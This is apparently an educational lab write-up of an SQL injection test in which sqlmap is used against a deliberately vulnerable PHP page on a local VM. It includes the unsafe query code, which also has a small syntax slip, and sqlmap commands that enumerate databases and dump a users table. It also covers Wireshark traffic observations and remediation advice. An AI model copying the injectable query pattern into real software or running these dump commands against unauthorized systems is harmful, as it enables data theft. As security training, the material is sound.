# SQL Injection Assessment Notes (Lab Environment)

> **Environment:** Authorized lab setup using Kali Linux as the attacker machine and a Windows VM as the target system. Network activity was additionally monitored and analyzed using Wireshark.

---

# Lab Setup

## Attacker Machine

* Kali Linux
* Tools Used:

  * sqlmap
  * Wireshark

## Target Machine

* Windows VM
* Apache 2.4.58
* PHP 8.2.12
* MySQL/MariaDB
* Vulnerable web application hosted on:

```text id="8q95l0"
http://192.168.56.108/LAB/search.php?id=1
```

---

# Objective

* Identify SQL injection vulnerabilities
* Detect backend DBMS
* Enumerate databases and tables
* Extract data from the vulnerable application
* Monitor attack traffic using Wireshark

# Preping Windows for SQL Injection
* Download XAMPP
* Create a folder in htdocs
* Name it LAB and create a text "search.php"
* Later change it's type from txt to PHP file
* In Windows explorer click on "View" and change it's name by clicking file extension
* <img width="2884" height="1817" alt="Screenshot 2026-05-08 180016" src="https://github.com/user-attachments/assets/a99b5149-dd33-4312-a3cb-18a5b5341266" />

   text:

  ```bash id="w3b7ih"
  <?php
  $conn = mysqli_connect("127.0.0.1", "root", "", "test");
  $id = $_GET['id'];
  $result = mysqli_query($conn, "SELECT * FROM users WHERE id =$id);
  $row = mysqli_fetch_assoc($result);
  echo "User Found: " . $row['username'];
  ?>
  ```<img width="3837" height="2211" alt="Screenshot 2026-05-08 125003" src="https://github.com/user-attachments/assets/fc46f687-20f4-469e-b3d5-3687dec28b76" />
<img width="3837" height="2211" alt="Screenshot 2026-05-08 125003" src="https://github.com/user-attachments/assets/1bfb09bd-da1e-493d-9231-ee194ae79661" />

  
* Before starting the attack in Kali Linux open "XAMPP" in Windows and click start on Apache and MySQL
<img width="3839" height="2076" alt="Screenshot 2026-05-06 150117" src="https://github.com/user-attachments/assets/eaeb2eff-ce97-4c97-8f4f-6e050ac219cd" />
 

---

# Initial SQLMap Scan

<img width="3839" height="2204" alt="SQL 1" src="https://github.com/user-attachments/assets/6fd05ed5-b314-4c35-a5c8-2fa64f6c4eb1" />


Command used:

```bash id="w3b7ih"
sqlmap -u "http://192.168.56.108/LAB/search.php?id=1" --dbs
```

---

# Vulnerability Analysis

## Vulnerable Parameter

The GET parameter `id` was confirmed vulnerable to SQL injection.

---

# SQL Injection Techniques Detected

sqlmap identified multiple SQL injection methods:

<img width="3837" height="2211" alt="Screenshot 2026-05-08 125003" src="https://github.com/user-attachments/assets/58f78ce5-21d8-49ed-957f-0643ea501f4a" />

### Boolean-Based Blind SQL Injection

```text id="s0pmv4"
AND boolean-based blind - WHERE or HAVING clause
```

### Error-Based SQL Injection

```text id="wzztw3"
MySQL >= 5.1 error-based - EXTRACTVALUE
```

### Time-Based Blind SQL Injection

```text id="iwylsa"
MySQL >= 5.0.12 time-based blind (SLEEP)
```

### UNION Query Injection

```text id="18mmlj"
Generic UNION query (NULL) - 2 columns
```

---

# Backend Information Identified

## Server Details

| Component        | Value           |
| ---------------- | --------------- |
| Operating System | Windows         |
| Web Server       | Apache 2.4.58   |
| PHP Version      | PHP 8.2.12      |
| Database         | MySQL / MariaDB |
| DBMS Version     | MySQL >= 5.1    |

---

# Database Enumeration

Command:

```bash id="k1z38r"
sqlmap -u "http://192.168.56.108/LAB/search.php?id=1" --dbs
```

<img width="3833" height="1917" alt="Screenshot 2026-05-08 111724" src="https://github.com/user-attachments/assets/d6a34e5e-b5f9-4cb5-be98-01640dbe666a" />

## Databases Found

```text id="g01kmb"
dvwa
information_schema
mysql
performance_schema
phpmyadmin
test
```

---

# Table Enumeration

Targeting the `test` database:

```bash id="mto5aq"
sqlmap -u "http://192.168.56.108/LAB/search.php?id=1" -D test --tables
```

## Tables Discovered

```text id="k88vgm"
users
```

---

# Data Dumping

Command:

```bash id="hrg8nq"
sqlmap -u "http://192.168.56.108/LAB/search.php?id=1" -D test -T users --dump
```

## Purpose

* Extract records from the `users` table
* Demonstrate successful exploitation
* Validate impact of the vulnerability

---


# Wireshark Network Analysis
## Objective

<img width="3839" height="2284" alt="Screenshot 2026-05-08 165700" src="https://github.com/user-attachments/assets/d31c3fc2-07fc-427a-bf10-0f45c68906a4" />

Wireshark was used to capture and inspect traffic between Kali Linux and the Windows target VM during the SQL injection assessment.

---

# Observations from Packet Capture

## HTTP Traffic Analysis

Observed:

* HTTP GET requests sent to:

<img width="3805" height="2281" alt="Screenshot 2026-05-08 170307" src="https://github.com/user-attachments/assets/601274b6-32d9-4a64-95a3-b7ccf07b600a" />

```text id="j7s1h6"
search.php?id=1
```

* Repeated payload testing by sqlmap
* Automated injection patterns
* Error-based payloads
* UNION query payloads
* Time-delay payloads using `SLEEP()`

---

# Indicators of SQL Injection Activity

The following behaviors were visible in captured traffic:

* Abnormal query parameters
* Repeated requests with modified payloads
* Delayed server responses during time-based injection tests
* Database error responses
* UNION SELECT payloads in HTTP requests

---

# Security Impact

Successful SQL injection exploitation may lead to:

* Unauthorized database access
* Sensitive information disclosure
* Credential dumping
* Authentication bypass
* Administrative compromise
* Potential remote code execution depending on server configuration

---

# Recommendations

## Input Validation

Validate and sanitize all user inputs.

Example:

```php id="vmn6cz"
$id = intval($_GET['id']);
```

---

## Use Prepared Statements

### Secure PHP PDO Example

```php id="kjs6hp"
$stmt = $pdo->prepare("SELECT * FROM users WHERE id = ?");
$stmt->execute([$id]);
```

---

## Disable Verbose Database Errors

Prevent database errors from being displayed to users.

---

## Deploy Web Application Firewall (WAF)

Use a WAF to detect and block SQL injection payloads.

---

## Apply Least Privilege

Restrict database account permissions to only required operations.

---

# Tools Used

| Tool          | Purpose                         |
| ------------- | ------------------------------- |
| Kali Linux    | Attacker machine                |
| sqlmap        | Automated SQL injection testing |
| Wireshark     | Network traffic analysis        |
| Apache        | Web server                      |
| PHP           | Web application backend         |
| MySQL/MariaDB | Database server                 |

---

# Conclusion

The assessment successfully demonstrated SQL injection exploitation against a vulnerable web application hosted on a Windows VM. sqlmap automated the discovery and exploitation process, while Wireshark provided visibility into the HTTP requests, payloads, and server responses exchanged during the attack lifecycle.

---

# Disclaimer

This activity was performed in a controlled lab environment for educational and authorized security testing purposes only. Unauthorized access or testing against systems without permission is illegal.
